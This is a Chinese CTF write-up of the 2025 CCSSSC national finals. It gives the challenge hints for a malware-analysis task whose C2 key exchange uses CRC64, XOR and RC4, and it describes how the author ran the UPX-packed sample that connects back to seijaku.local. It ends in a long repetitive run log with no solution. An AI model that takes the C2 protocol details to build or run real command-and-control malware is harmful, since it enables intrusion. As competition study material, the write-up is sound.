<!-- 来源：https://bili33.top/posts/CTF-CCSSSC2025-National-Finals ｜ 抓取：2026-10-13 17:48 ｜ 发布：2025-05-25 -->
# 第十八届软件系统安全赛 CCSSSC 2025 全国总决赛复盘（旅行日记） | GamerNoTitle

> 赛事：2025软件系统安全赛全国总决赛 ｜ 方向：misc ｜ 原文：https://bili33.top/posts/CTF-CCSSSC2025-National-Finals
> 发布日期：2025-05-25 ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

NOTE 我们 CTF 玩家就是拿着台电脑过去一开坐一天就结束了 —— Ron#1337

NOTE

我们 CTF 玩家就是拿着台电脑过去一开坐一天就结束了 —— Ron#1337

没错，在 5.17-5.18，我们 Volcania 参加了第十八届软件系统安全赛攻防赛全国总决赛

这次说是总决赛，但其实队我们队伍来说应该是公费旅游环节，我们在这场总决赛中确确实实爆零了(┬＿┬)

## 比赛

NOTE 不是哥们？湖南大学还能停电的啊？？？开赛前半个小时停电了，连电灯都没了，大概率是过载了…… 后来给了我们附件压缩包，说密码一起给，结果到电恢复了都没给 =-=

NOTE

不是哥们？湖南大学还能停电的啊？？？开赛前半个小时停电了，连电灯都没了，大概率是过载了……

后来给了我们附件压缩包，说密码一起给，结果到电恢复了都没给 =-=

本次比赛总共有十道题目，并且出现了很明显的领域交叉情况（就是说 re 带 misc 之类的这种情况），而且涉及到的知识点也非常地广

### Seijaku

seijaku提示：1、/openapi.json Seijaku提示：2、大概就是用给定的固定密钥 + 当前 Unix 秒级时间戳进行 CRC64，把这个值发送给 C2 服务器，然后和固定密钥进行循环异或作为本次 RC4 加密密钥。 Seijaku提示：3、user:user

seijaku提示：1、/openapi.json

Seijaku提示：2、大概就是用给定的固定密钥 + 当前 Unix 秒级时间戳进行 CRC64，把这个值发送给 C2 服务器，然后和固定密钥进行循环异或作为本次 RC4 加密密钥。

Seijaku提示：3、user:user

最开始拿到附件，给了一个流量包，从流量包可以提取到一个附件，并且通过链接可以得到以下信息

此文件是一个二进制文件（ /binary ）

此文件的反向连接地址为 seijaku.local

此文件经过 upx 压缩

拿下来以后第一件事情是 UPX 解压

题目里面还提供了一个 project.tar.gz ，解压一下发现是一个 python 的 venv 环境，可以激活一下

```
$
 source
 .venv/bin/activate
```

接着尝试运行一次二进制文件

```
$
 chmod
 +x
 bin

$
 ./bin
 >
 output.log
 2>&1
```

运行时之后会执行类似扫描的操作

```
./bin: 1: 0000: not found
./bin: 2: 0010: not found
./bin: 3: 0020: not found
./bin: 4: 0030: not found
./bin: 5: 0040: not found
./bin: 6: 0050: not found
./bin: 7: 0060: not found
./bin: 8: 0070: not found
./bin: 9: 0080: not found
./bin: 10: 0090: not found
./bin: 11: 00a0: not found
./bin: 12: 00b0: not found
./bin: 13: 00c0: not found
./bin: 14: 00d0: not found
./bin: 15: 00e0: not found
./bin: 16: 00f0: not found
./bin: 17: 0100: not found
./bin: 18: 0110: not found
./bin: 19: 0120: not found
./bin: 20: 0130: not found
./bin: 21: 0140: not found
./bin: 22: 0150: not found
./bin: 23: 0160: not found
./bin: 24: 0170: not found
./bin: 25: 0180: not found
./bin: 26: 0190: not found
./bin: 27: 01a0: not found
./bin: 28: 01b0: not found
./bin: 29: 01c0: not found
./bin: 30: 01d0: not found
./bin: 31: 01e0: not found
./bin: 32: 01f0: not found
./bin: 33: 0200: not found
./bin: 34: 0210: not found
./bin: 35: 0220: not found
./bin: 36: 0230: not found
./bin: 37: 0240: not found
./bin: 38: 0250: not found
./bin: 39: 0260: not found
./bin: 40: 0270: not found
./bin: 41: 0280: not found
./bin: 42: 0290: not found
./bin: 43: 02a0: not found
./bin: 44: 02b0: not found
./bin: 45: 02c0: not found
./bin: 46: 02d0: not found
./bin: 47: 02e0: not found
./bin: 48: 02f0: not found
./bin: 49: 0300: not found
./bin: 50: 0310: not found
./bin: 51: 0320: not found
./bin: 52: 0330: not found
./bin: 53: 0340: not found
./bin: 54: 0350: not found
./bin: 55: 0360: not found
./bin: 56: 0370: not found
./bin: 57: 0380: not found
./bin: 58: 0390: not found
./bin: 59: 03a0: not found
./bin: 60: 03b0: not found
./bin: 61: 03c0: not found
./bin: 62: 03d0: not found
./bin: 63: 03e0: not found
./bin: 64: 03f0: not found
./bin: 65: 0400: not found
./bin: 66: 0410: not found
./bin: 67: 0420: not found
./bin: 68: 0430: not found
./bin: 69: 0440: not found
./bin: 70: 0450: not found
./bin: 71: 0460: not found
./bin: 72: 0470: not found
./bin: 73: 0480: not found
./bin: 74: 0490: not found
./bin: 75: 04a0: not found
./bin: 76: 04b0: not found
./bin: 77: 04c0: not found
./bin: 78: 04d0: not found
./bin: 79: 04e0: not found
./bin: 80: 04f0: not found
./bin: 81: 0500: not found
./bin: 82: 0510: not found
./bin: 83: 0520: not found
./bin: 84: 0530: not found
./bin: 85: 0540: not found
./bin: 86: 0550: not found
./bin: 87: 0560: not found
./bin: 88: 0570: not found
./bin: 89: 0580: not found
./bin: 90: 0590: not found
./bin: 91: 05a0: not found
./bin: 92: 05b0: not found
./bin: 93: 05c0: not found
./bin: 94: 05d0: not found
./bin: 95: 05e0: not found
./bin: 96: 05f0: not found
./bin: 97: 0600: not found
./bin: 98: 0610: not found
./bin: 99: 0620: not found
./bin: 100: 0630: not found
./bin: 101: 0640: not found
./bin: 102: 0650: not found
./bin: 103: 0660: not found
./bin: 104: 0670: not found
./bin: 105: 0680: not found
./bin: 106: 0690: not found
./bin: 107: 06a0: not found
./bin: 108: 06b0: not found
./bin: 109: 06c0: not found
./bin: 110: 06d0: not found
./bin: 111: 06e0: not found
./bin: 112: 06f0: not found
./bin: 113: 0700: not found
./bin: 114: 0710: not found
./bin: 115: 0720: not found
./bin: 116: 0730: not found
./bin: 117: 0740: not found
./bin: 118: 0750: not found
./bin: 119: 0760: not found
./bin: 120: 0770: not found
./bin: 121: 0780: not found
./bin: 122: 0790: not found
./bin: 123: 07a0: not found
./bin: 124: 07b0: not found
./bin: 125: 07c0: not found
./bin: 126: 07d0: not found
./bin: 127: 07e0: not found
./bin: 128: 07f0: not found
./bin: 129: 0800: not found
./bin: 130: 0810: not found
./bin: 131: 0820: not found
./bin: 132: 0830: not found
./bin: 133: 0840: not found
./bin: 134: 0850: not found
./bin: 135: 0860: not found
./bin: 136: 0870: not found
./bin: 137: 0880: not found
./bin: 138: 0890: not found
./bin: 139: 08a0: not found
./bin: 140: 08b0: not found
./bin: 141: 08c0: not found
./bin: 142: 08d0: not found
./bin: 143: 08e0: not found
./bin: 144: 08f0: not found
./bin: 145: 0900: not found
./bin: 146: 0910: not found
./bin: 147: 0920: not found
./bin: 148: 0930: not found
./bin: 149: 0940: not found
./bin: 150: 0950: not found
./bin: 151: 0960: not found
./bin: 152: 0970: not found
./bin: 153: 0980: not found
./bin: 154: 0990: not found
./bin: 155: 09a0: not found
./bin: 156: 09b0: not found
./bin: 157: 09c0: not found
./bin: 158: 09d0: not found
./bin: 159: 09e0: not found
./bin: 160: 09f0: not found
./bin: 161: 0a00: not found
./bin: 162: 0a10: not found
./bin: 163: 0a20: not found
./bin: 164: 0a30: not found
./bin: 165: 0a40: not found
./bin: 166: 0a50: not found
./bin: 167: 0a60: not found
./bin: 168: 0a70: not found
./bin: 169: 0a80: not found
./bin: 170: 0a90: not found
./bin: 171: 0aa0: not found
./bin: 172: 0ab0: not found
./bin: 173: 0ac0: not found
./bin: 174: 0ad0: not found
./bin: 175: 0ae0: not found
./bin: 176: 0af0: not found
./bin: 177: 0b00: not found
./bin: 178: 0b10: not found
./bin: 179: 0b20: not found
./bin: 180: 0b30: not found
./bin: 181: 0b40: not found
./bin: 182: 0b50: not found
./bin: 183: 0b60: not found
./bin: 184: 0b70: not found
./bin: 185: 0b80: not found
./bin: 186: 0b90: not found
./bin: 187: 0ba0: not found
./bin: 188: 0bb0: not found
./bin: 189: 0bc0: not found
./bin: 190: 0bd0: not found
./bin: 191: 0be0: not found
./bin: 192: 0bf0: not found
./bin: 193: 0c00: not found
./bin: 194: 0c10: not found
./bin: 195: 0c20: not found
./bin: 196: 0c30: not found
./bin: 197: 0c40: not found
./bin: 198: 0c50: not found
./bin: 199: 0c60: not found
./bin: 200: 0c70: not found
./bin: 201: 0c80: not found
./bin: 202: 0c90: not found
./bin: 203: 0ca0: not found
./bin: 204: 0cb0: not found
./bin: 205: 0cc0: not found
./bin: 206: 0cd0: not found
./bin: 207: 0ce0: not found
./bin: 208: 0cf0: not found
./bin: 209: 0d00: not found
./bin: 210: 0d10: not found
./bin: 211: 0d20: not found
./bin: 212: 0d30: not found
./bin: 213: 0d40: not found
./bin: 214: 0d50: not found
./bin: 215: 0d60: not found
./bin: 216: 0d70: not found
./bin: 217: 0d80: not found
./bin: 218: 0d90: not found
./bin: 219: 0da0: not found
./bin: 220: 0db0: not found
./bin: 221: 0dc0: not found
./bin: 222: 0dd0: not found
./bin: 223: 0de0: not found
./bin: 224: 0df0: not found
./bin: 225: 0e00: not found
./bin: 226: 0e10: not found
./bin: 227: 0e20: not found
./bin: 228: 0e30: not found
./bin: 229: 0e40: not found
./bin: 230: 0e50: not found
./bin: 231: 0e60: not found
./bin: 232: 0e70: not found
./bin: 233: 0e80: not found
./bin: 234: 0e90: not found
./bin: 235: 0ea0: not found
./bin: 236: 0eb0: not found
./bin: 237: 0ec0: not found
./bin: 238: 0ed0: not found
./bin: 239: 0ee0: not found
./bin: 240: 0ef0: not found
./bin: 241: 0f00: not found
./bin: 242: 0f10: not found
./bin: 243: 0f20: not found
./bin: 244: 0f30: not found
./bin: 245: 0f40: not found
./bin: 246: 0f50: not found
./bin: 247: 0f60: not found
./bin: 248: 0f70: not found
./bin: 249: 0f80: not found
./bin: 250: 0f90: not found
./bin: 251: 0fa0: not found
./bin: 252: 0fb0: not found
./bin: 253: 0fc0: not found
./bin: 254: 0fd0: not found
./bin: 255: 0fe0: not found
./bin: 256: 0ff0: not found
./bin: 257: 1000: not found
./bin: 258: 1010: not found
./bin: 259: 1020: not found
./bin: 260: 1030: not found
./bin: 261: 1040: Permission denied
./bin: 262: 1050: not found
./bin: 263: 1060: not found
./bin: 264: 1070: not found
./bin: 265: 1080: not found
./bin: 266: 1090: not found
./bin: 267: 10a0: not found
./bin: 268: 10b0: not found
./bin: 269: 10c0: not found
./bin: 270: 10d0: not found
./bin: 271: 10e0: not found
./bin: 272: 10f0: not found
./bin: 273: 1100: not found
./bin: 274: 1110: not found
./bin: 275: 1120: not found
./bin: 276: 1130: not found
./bin: 277: 1140: not found
./bin: 278: 1150: not found
./bin: 279: 1160: not found
./bin: 280: 1170: not found
./bin: 281: 1180: not found
./bin: 282: 1190: not found
./bin: 283: 11a0: not found
./bin: 284: 11b0: not found
./bin: 285: 11c0: not found
./bin: 286: 11d0: not found
./bin: 287: 11e0: not found
./bin: 288: 11f0: not found
./bin: 289: 1200: not found
./bin: 290: 1210: not found
./bin: 291: 1220: not found
./bin: 292: 1230: not found
./bin: 293: 1240: not found
./bin: 294: 1250: not found
./bin: 295: 1260: not found
./bin: 296: 1270: not found
./bin: 297: 1280: not found
./bin: 298: 1290: not found
./bin: 299: 12a0: not found
./bin: 300: 12b0: not found
./bin: 301: 12c0: not found
./bin: 302: 12d0: not found
./bin: 303: 12e0: not found
./bin: 304: 12f0: not found
./bin: 305: 1300: not found
./bin: 306: 1310: not found
./bin: 307: 1320: not found
./bin: 308: 1330: not found
./bin: 309: 1340: not found
./bin: 310: 1350: not found
./bin: 311: 1360: not found
./bin: 312: 1370: not found
./bin: 313: 1380: not found
./bin: 314: 1390: not found
./bin: 315: 13a0: not found
./bin: 316: 13b0: not found
./bin: 317: 13c0: not found
./bin: 318: 13d0: not found
./bin: 319: 13e0: not found
./bin: 320: 13f0: not found
./bin: 321: 1400: not found
./bin: 322: 1410: not found
./bin: 323: 1420: not found
./bin: 324: 1430: not found
./bin: 325: 1440: not found
./bin: 326: 1450: not found
./bin: 327: 1460: not found
./bin: 328: 1470: not found
./bin: 329: 1480: not found
./bin: 330: 1490: not found
./bin: 331: 14a0: not found
./bin: 332: 14b0: not found
./bin: 333: 14c0: not found
./bin: 334: 14d0: not found
./bin: 335: 14e0: not found
./bin: 336: 14f0: not found
./bin: 337: 1500: not found
./bin: 338: 1510: not found
./bin: 339: 1520: not found
./bin: 340: 1530: not found
./bin: 341: 1540: not found
./bin: 342: 1550: not found
./bin: 343: 1560: not found
./bin: 344: 1570: not found
./bin: 345: 1580: not found
./bin: 346: 1590: not found
./bin: 347: 15a0: not found
./bin: 348: 15b0: not found
./bin: 349: 15c0: not found
./bin: 350: 15d0: not found
./bin: 351: 15e0: not found
./bin: 352: 15f0: not found
./bin: 353: 1600: not found
./bin: 354: 1610: not found
./bin: 355: 1620: not found
./bin: 356: 1630: not found
./bin: 357: 1640: not found
./bin: 358: 1650: not found
./bin: 359: 1660: not found
./bin: 360: 1670: not found
./bin: 361: 1680: not found
./bin: 362: 1690: not found
./bin: 363: 16a0: not found
./bin: 364: 16b0: not found
./bin: 365: 16c0: not found
./bin: 366: 16d0: not found
./bin: 367: 16e0: not found
./bin: 368: 16f0: not found
./bin: 369: 1700: not found
./bin: 370: 1710: not found
./bin: 371: 1720: not found
./bin: 372: 1730: not found
./bin: 373: 1740: not found
./bin: 374: 1750: not found
./bin: 375: 1760: not found
./bin: 376: 1770: not found
./bin: 377: 1780: not found
./bin: 378: 1790: not found
./bin: 379: 17a0: not found
./bin: 380: 17b0: not found
./bin: 381: 17c0: not found
./bin: 382: 17d0: not found
./bin: 383: 17e0: not found
./bin: 384: 17f0: not found
./bin: 385: 1800: not found
./bin: 386: 1810: not found
./bin: 387: 1820: not found
./bin: 388: 1830: not found
./bin: 389: 1840: not found
./bin: 390: 1850: not found
./bin: 391: 1860: not found
./bin: 392: 1870: not found
./bin: 393: 1880: not found
./bin: 394: 1890: not found
./bin: 395: 18a0: not found
./bin: 396: 18b0: not found
./bin: 397: 18c0: not found
./bin: 398: 18d0: not found
./bin: 399: 18e0: not found
./bin: 400: 18f0: not found
./bin: 401: 1900: not found
./bin: 402: 1910: not found
./bin: 403: 1920: not found
./bin: 404: 1930: not found
./bin: 405: 1940: not found
./bin: 406: 1950: not found
./bin: 407: 1960: not found
./bin: 408: 1970: not found
./bin: 409: 1980: not found
./bin: 410: 1990: not found
./bin: 411: 19a0: not found
./bin: 412: 19b0: not found
./bin: 413: 19c0: not found
./bin: 414: 19d0: not found
./bin: 415: 19e0: not found
./bin: 416: 19f0: not found
./bin: 417: 1a00: not found
./bin: 418: 1a10: not found
./bin: 419: 1a20: not found
./bin: 420: 1a30: not found
./bin: 421: 1a40: not found
./bin: 422: 1a50: not found
./bin: 423: 1a60: not found
./bin: 424: 1a70: not found
./bin: 425: 1a80: not found
./bin: 426: 1a90: not found
./bin: 427: 1aa0: not found
./bin: 428: 1ab0: not found
./bin: 429: 1ac0: not found
./bin: 430: 1ad0: not found
./bin: 431: 1ae0: not found
./bin: 432: 1af0: not found
./bin: 433: 1b00: not found
./bin: 434: 1b10: not found
./bin: 435: 1b20: not found
./bin: 436: 1b30: not found
./bin: 437: 1b40: not found
./bin: 438: 1b50: not found
./bin: 439: 1b60: not found
./bin: 440: 1b70: not found
./bin: 441: 1b80: not found
./bin: 442: 1b90: not found
./bin: 443: 1ba0: not found
./bin: 444: 1bb0: not found
./bin: 445: 1bc0: not found
./bin: 446: 1bd0: not found
./bin: 447: 1be0: not found
./bin: 448: 1bf0: not found
./bin: 449: 1c00: not found
./bin: 450: 1c10: not found
./bin: 451: 1c20: not found
./bin: 452: 1c30: not found
./bin: 453: 1c40: not found
./bin: 454: 1c50: not found
./bin: 455: 1c60: not found
./bin: 456: 1c70: not found
./bin: 457: 1c80: not found
./bin: 458: 1c90: not found
./bin: 459: 1ca0: not found
./bin: 460: 1cb0: not found
./bin: 461: 1cc0: not found
./bin: 462: 1cd0: not found
./bin: 463: 1ce0: not found
./bin: 464: 1cf0: not found
./bin: 465: 1d00: not found
./bin: 466: 1d10: not found
./bin: 467: 1d20: not found
./bin: 468: 1d30: not found
./bin: 469: 1d40: not found
./bin: 470: 1d50: not found
./bin: 471: 1d60: not found
./bin: 472: 1d70: not found
./bin: 473: 1d80: not found
./bin: 474: 1d90: not found
./bin: 475: 1da0: not found
./bin: 476: 1db0: not found
./bin: 477: 1dc0: not found
./bin: 478: 1dd0: not found
./bin: 479: 1de0: not found
./bin: 480: 1df0: not found
./bin: 481: 1e00: not found
./bin: 482: 1e10: not found
./bin: 483: 1e20: not found
./bin: 484: 1e30: not found
./bin: 485: 1e40: not found
./bin: 486: 1e50: not found
./bin: 487: 1e60: not found
./bin: 488: 1e70: not found
./bin: 489: 1e80: not found
./bin: 490: 1e90: not found
./bin: 491: 1ea0: not found
./bin: 492: 1eb0: not found
./bin: 493: 1ec0: not found
./bin: 494: 1ed0: not found
./bin: 495: 1ee0: not found
./bin: 496: 1ef0: not found
./bin: 497: 1f00: not found
./bin: 498: 1f10: not found
./bin: 499: 1f20: not found
./bin: 500: 1f30: not found
./bin: 501: 1f40: not found
./bin: 502: 1f50: not found
./bin: 503: 1f60: not found
./bin: 504: 1f70: not found
./bin: 505: 1f80: not found
./bin: 506: 1f90: not found
./bin: 507: 1fa0: not found
./bin: 508: 1fb0: not found
./bin: 509: 1fc0: not found
./bin: 510: 1fd0: not found
./bin: 511: 1fe0: not found
./bin: 512: 1ff0: not found
./bin: 513: 2000: not found
./bin: 514: 2010: not found
./bin: 515: 2020: not found
./bin: 516: 2030: not found
./bin: 517: 2040: not found
./bin: 518: 2050: not found
./bin: 519: 2060: not found
./bin: 520: 2070: not found
./bin: 521: 2080: not found
./bin: 522: 2090: not found
./bin: 523: 20a0: not found
./bin: 524: 20b0: not found
./bin: 525: 20c0: not found
./bin: 526: 20d0: not found
./bin: 527: 20e0: not found
./bin: 528: 20f0: not found
./bin: 529: 2100: not found
./bin: 530: 2110: not found
./bin: 531: 2120: not found
./bin: 532: 2130: not found
./bin: 533: 2140: not found
./bin: 534: 2150: not found
./bin: 535: 2160: not found
./bin: 536: 2170: not found
./bin: 537: 2180: not found
./bin: 538: 2190: not found
./bin: 539: 21a0: not found
./bin: 540: 21b0: not found
./bin: 541: 21c0: not found
./bin: 542: 21d0: not found
./bin: 543: 21e0: not found
./bin: 544: 21f0: not found
./bin: 545: 2200: not found
./bin: 546: 2210: not found
./bin: 547: 2220: not found
./bin: 548: 2230: not found
./bin: 549: 2240: not found
./bin: 550: 2250: not found
./bin: 551: 2260: not found
./bin: 552: 2270: not found
./bin: 553: 2280: not found
./bin: 554: 2290: not found
./bin: 555: 22a0: not found
./bin: 556: 22b0: not found
./bin: 557: 22c0: not found
./bin: 558: 22d0: not found
./bin: 559: 22e0: not found
./bin: 560: 22f0: not found
./bin: 561: 2300: not found
./bin: 562: 2310: not found
./bin: 563: 2320: not found
./bin: 564: 2330: not found
./bin: 565: 2340: not found
./bin: 566: 2350: not found
./bin: 567: 2360: not found
./bin: 568: 2370: not found
./bin: 569: 2380: not found
./bin: 570: 2390: not found
./bin: 571: 23a0: not found
./bin: 572: 23b0: not found
./bin: 573: 23c0: not found
./bin: 574: 23d0: not found
./bin: 575: 23e0: not found
./bin: 576: 23f0: not found
./bin: 577: 2400: not found
./bin: 578: 2410: not found
./bin: 579: 2420: not found
./bin: 580: 2430: not found
./bin: 581: 2440: not found
./bin: 582: 2450: not found
./bin: 583: 2460: not found
./bin: 584: 2470: not found
./bin: 585: 2480: not found
./bin: 586: 2490: not found
./bin: 587: 24a0: not found
./bin: 588: 24b0: not found
./bin: 589: 24c0: not found
./bin: 590: 24d0: not found
./bin: 591: 24e0: not found
./bin: 592: 24f0: not found
./bin: 593: 2500: not found
./bin: 594: 2510: not found
./bin: 595: 2520: not found
./bin: 596: 2530: not found
./bin: 597: 2540: not found
./bin: 598: 2550: not found
./bin: 599: 2560: not found
./bin: 600: 2570: not found
./bin: 601: 2580: not found
./bin: 602: 2590: not found
./bin: 603: 25a0: not found
./bin: 604: 25b0: not found
./bin: 605: 25c0: not found
./bin: 606: 25d0: not found
./bin: 607: 25e0: not found
./bin: 608: 25f0: not found
./bin: 609: 2600: not found
./bin: 610: 2610: not found
./bin: 611: 2620: not found
./bin: 612: 2630: not found
./bin: 613: 2640: not found
./bin: 614: 2650: not found
./bin: 615: 2660: not found
./bin: 616: 2670: not found
./bin: 617: 2680: not found
./bin: 618: 2690: not found
./bin: 619: 26a0: not found
./bin: 620: 26b0: not found
./bin: 621: 26c0: not found
./bin: 622: 26d0: not found
./bin: 623: 26e0: not found
./bin: 624: 26f0: not found
./bin: 625: 2700: not found
./bin: 626: 2710: not found
./bin: 627: 2720: not found
./bin: 628: 2730: not found
./bin: 629: 2740: not found
./bin: 630: 2750: not found
./bin: 631: 2760: not found
./bin: 632: 2770: not found
./bin: 633: 2780: not found
./bin: 634: 2790: not found
./bin: 635: 27a0: not found
./bin: 636: 27b0: not found
./bin: 637: 27c0: not found
./bin: 638: 27d0: not found
./bin: 639: 27e0: not found
./bin: 640: 27f0: not found
./bin: 641: 2800: not found
./bin: 642: 2810: not found
./bin: 643: 2820: not found
./bin: 644: 2830: not found
./bin: 645: 2840: not found
./bin: 646: 2850: not found
./bin: 647: 2860: not found
./bin: 648: 2870: not found
./bin: 649: 2880: not found
./bin: 650: 2890: not found
./bin: 651: 28a0: not found
./bin: 652: 28b0: not found
./bin: 653: 28c0: not found
./bin: 654: 28d0: not found
./bin: 655: 28e0: not found
./bin: 656: 28f0: not found
./bin: 657: 2900: not found
./bin: 658: 2910: not found
./bin: 659: 2920: not found
./bin: 660: 2930: not found
./bin: 661: 2940: not found
./bin: 662: 2950: not found
./bin: 663: 2960: not found
./bin: 664: 2970: not found
./bin: 665: 2980: not found
./bin: 666: 2990: not found
./bin: 667: 29a0: not found
./bin: 668: 29b0: not found
./bin: 669: 29c0: not found
./bin: 670: 29d0: not found
./bin: 671: 29e0: not found
./bin: 672: 29f0: not found
./bin: 673: 2a00: not found
./bin: 674: 2a10: not found
./bin: 675: 2a20: not found
./bin: 676: 2a30: not found
./bin: 677: 2a40: not found
./bin: 678: 2a50: not found
./bin: 679: 2a60: not found
./bin: 680: 2a70: not found
./bin: 681: 2a80: not found
./bin: 682: 2a90: not found
./bin: 683: 2aa0: not found
./bin: 684: 2ab0: not found
./bin: 685: 2ac0: not found
./bin: 686: 2ad0: not found
./bin: 687: 2ae0: not found
./bin: 688: 2af0: not found
./bin: 689: 2b00: not found
./bin: 690: 2b10: not found
./bin: 691: 2b20: not found
./bin: 692: 2b30: not found
./bin: 693: 2b40: not found
./bin: 694: 2b50: not found
./bin: 695: 2b60: not found
./bin: 696: 2b70: not found
./bin: 697: 2b80: not found
./bin: 698: 2b90: not found
./bin: 699: 2ba0: not found
./bin: 700: 2bb0: not found
./bin: 701: 2bc0: not found
./bin: 702: 2bd0: not found
./bin: 703: 2be0: not found
./bin: 704: 2bf0: not found
./bin: 705: 2c00: not found
./bin: 706: 2c10: not found
./bin: 707: 2c20: not found
./bin: 708: 2c30: not found
./bin: 709: 2c40: not found
./bin: 710: 2c50: not found
./bin: 711: 2c60: not found
./bin: 712: 2c70: not found
./bin: 713: 2c80: not found
./bin: 714: 2c90: not found
./bin: 715: 2ca0: not found
./bin: 716: 2cb0: not found
./bin: 717: 2cc0: not found
./bin: 718: 2cd0: not found
./bin: 719: 2ce0: not found
./bin: 720: 2cf0: not found
./bin: 721: 2d00: not found
./bin: 722: 2d10: not found
./bin: 723: 2d20: not found
./bin: 724: 2d30: not found
./bin: 725: 2d40: not found
./bin: 726: 2d50: not found
./bin: 727: 2d60: not found
./bin: 728: 2d70: not found
./bin: 729: 2d80: not found
./bin: 730: 2d90: not found
./bin: 731: 2da0: not found
./bin: 732: 2db0: not found
./bin: 733: 2dc0: not found
./bin: 734: 2dd0: not found
./bin: 735: 2de0: not found
./bin: 736: 2df0: not found
./bin: 737: 2e00: not found
./bin: 738: 2e10: not found
./bin: 739: 2e20: not found
./bin: 740: 2e30: not found
./bin: 741: 2e40: not found
./bin: 742: 2e50: not found
./bin: 743: 2e60: not found
./bin: 744: 2e70: not found
./bin: 745: 2e80: not found
./bin: 746: 2e90: not found
./bin: 747: 2ea0: not found
./bin: 748: 2eb0: not found
./bin: 749: 2ec0: not found
./bin: 750: 2ed0: not found
./bin: 751: 2ee0: not found
./bin: 752: 2ef0: not found
./bin: 753: 2f00: not found
./bin: 754: 2f10: not found
./bin: 755: 2f20: not found
./bin: 756: 2f30: not found
./bin: 757: 2f40: not found
./bin: 758: 2f50: not found
./bin: 759: 2f60: not found
./bin: 760: 2f70: not found
./bin: 761: 2f80: not found
./bin: 762: 2f90: not found
./bin: 763: 2fa0: not found
./bin: 764: 2fb0: not found
./bin: 765: 2fc0: not found
./bin: 766: 2fd0: not found
./bin: 767: 2fe0: not found
./bin: 768: 2ff0: not found
./bin: 769: 3000: not found
./bin: 770: 3010: not found
./bin: 771: 3020: not found
./bin: 772: 3030: not found
./bin: 773: 3040: not found
./bin: 774: 3050: not found
./bin: 775: 3060: not found
./bin: 776: 3070: not found
./bin: 777: 3080: not found
./bin: 778: 3090: not found
./bin: 779: 30a0: not found
./bin: 780: 30b0: not found
./bin: 781: 30c0: not found
./bin: 782: 30d0: not found
./bin: 783: 30e0: not found
./bin: 784: 30f0: not found
./bin: 785: 3100: not found
./bin: 786: 3110: not found
./bin: 787: 3120: not found
./bin: 788: 3130: not found
./bin: 789: 3140: not found
./bin: 790: 3150: not found
./bin: 791: 3160: not found
./bin: 792: 3170: not found
./bin: 793: 3180: not found
./bin: 794: 3190: not found
./bin: 795: 31a0: not found
./bin: 796: 31b0: not found
./bin: 797: 31c0: not found
./bin: 798: 31d0: not found
./bin: 799: 31e0: not found
./bin: 800: 31f0: not found
./bin: 801: 3200: not found
./bin: 802: 3210: not found
./bin: 803: 3220: not found
./bin: 804: 3230: not found
./bin: 805: 3240: not found
./bin: 806: 3250: not found
./bin: 807: 3260: not found
./bin: 808: 3270: not found
./bin: 809: 3280: not found
./bin: 810: 3290: not found
./bin: 811: 32a0: not found
./bin: 812: 32b0: not found
./bin: 813: 32c0: not found
./bin: 814: 32d0: not found
./bin: 815: 32e0: not found
./bin: 816: 32f0: not found
./bin: 817: 3300: not found
./bin: 818: 3310: not found
./bin: 819: 3320: not found
./bin: 820: 3330: not found
./bin: 821: 3340: not found
./bin: 822: 3350: not found
./bin: 823: 3360: not found
./bin: 824: 3370: not found
./bin: 825: 3380: not found
./bin: 826: 3390: not found
./bin: 827: 33a0: not found
./bin: 828: 33b0: not found
./bin: 829: 33c0: not found
./bin: 830: 33d0: not found
./bin: 831: 33e0: not found
./bin: 832: 33f0: not found
./bin: 833: 3400: not found
./bin: 834: 3410: not found
./bin: 835: 3420: not found
./bin: 836: 3430: not found
./bin: 837: 3440: not found
./bin: 838: 3450: not found
./bin: 839: 3460: not found
./bin: 840: 3470: not found
./bin: 841: 3480: not found
./bin: 842: 3490: not found
./bin: 843: 34a0: not found
./bin: 844: 34b0: not found
./bin: 845: 34c0: not found
./bin: 846: 34d0: not found
./bin: 847: 34e0: not found
./bin: 848: 34f0: not found
./bin: 849: 3500: not found
./bin: 850: 3510: not found
./bin: 851: 3520: not found
./bin: 852: 3530: not found
./bin: 853: 3540: not found
./bin: 854: 3550: not found
./bin: 855: 3560: not found
./bin: 856: 3570: not found
./bin: 857: 3580: not found
./bin: 858: 3590: not found
./bin: 859: 35a0: not found
./bin: 860: 35b0: not found
./bin: 861: 35c0: not found
./bin: 862: 35d0: not found
./bin: 863: 35e0: not found
./bin: 864: 35f0: not found
./bin: 865: 3600: not found
./bin: 866: 3610: not found
./bin: 867: 3620: not found
./bin: 868: 3630: not found
./bin: 869: 3640: not found
./bin: 870: 3650: not found
./bin: 871: 3660: not found
./bin: 872: 3670: not found
./bin: 873: 3680: not found
./bin: 874: 3690: not found
./bin: 875: 36a0: not found
./bin: 876: 36b0: not found
./bin: 877: 36c0: not found
./bin: 878: 36d0: not found
./bin: 879: 36e0: not found
./bin: 880: 36f0: not found
./bin: 881: 3700: not found
./bin: 882: 3710: not found
./bin: 883: 3720: not found
./bin: 884: 3730: not found
./bin: 885: 3740: not found
./bin: 886: 3750: not found
./bin: 887: 3760: not found
./bin: 888: 3770: not found
./bin: 889: 3780: not found
./bin: 890: 3790: not found
./bin: 891: 37a0: not found
./bin: 892: 37b0: not found
./bin: 893: 37c0: not found
./bin: 894: 37d0: not found
./bin: 895: 37e0: not found
./bin: 896: 37f0: not found
./bin: 897: 3800: not found
./bin: 898: 3810: not found
./bin: 899: 3820: not found
./bin: 900: 3830: not found
./bin: 901: 3840: not found
./bin: 902: 3850: not found
./bin: 903: 3860: not found
./bin: 904: 3870: not found
./bin: 905: 3880: not found
./bin: 906: 3890: not found
./bin: 907: 38a0: not found
./bin: 908: 38b0: not found
./bin: 909: 38c0: not found
./bin: 910: 38d0: not found
./bin: 911: 38e0: not found
./bin: 912: 38f0: not found
./bin: 913: 3900: not found
./bin: 914: 3910: not found
./bin: 915: 3920: not found
./bin: 916: 3930: not found
./bin: 917: 3940: not found
./bin: 918: 3950: not found
./bin: 919: 3960: not found
./bin: 920: 3970: not found
./bin: 921: 3980: not found
./bin: 922: 3990: not found
./bin: 923: 39a0: not found
./bin: 924: 39b0: not found
./bin: 925: 39c0: not found
./bin: 926: 39d0: not found
./bin: 927: 39e0: not found
./bin: 928: 39f0: not found
./bin: 929: 3a00: not found
./bin: 930: 3a10: not found
./bin: 931: 3a20: not found
./bin: 932: 3a30: not found
./bin: 933: 3a40: not found
./bin: 934: 3a50: not found
./bin: 935: 3a60: not found
./bin: 936: 3a70: not found
./bin: 937: 3a80: not found
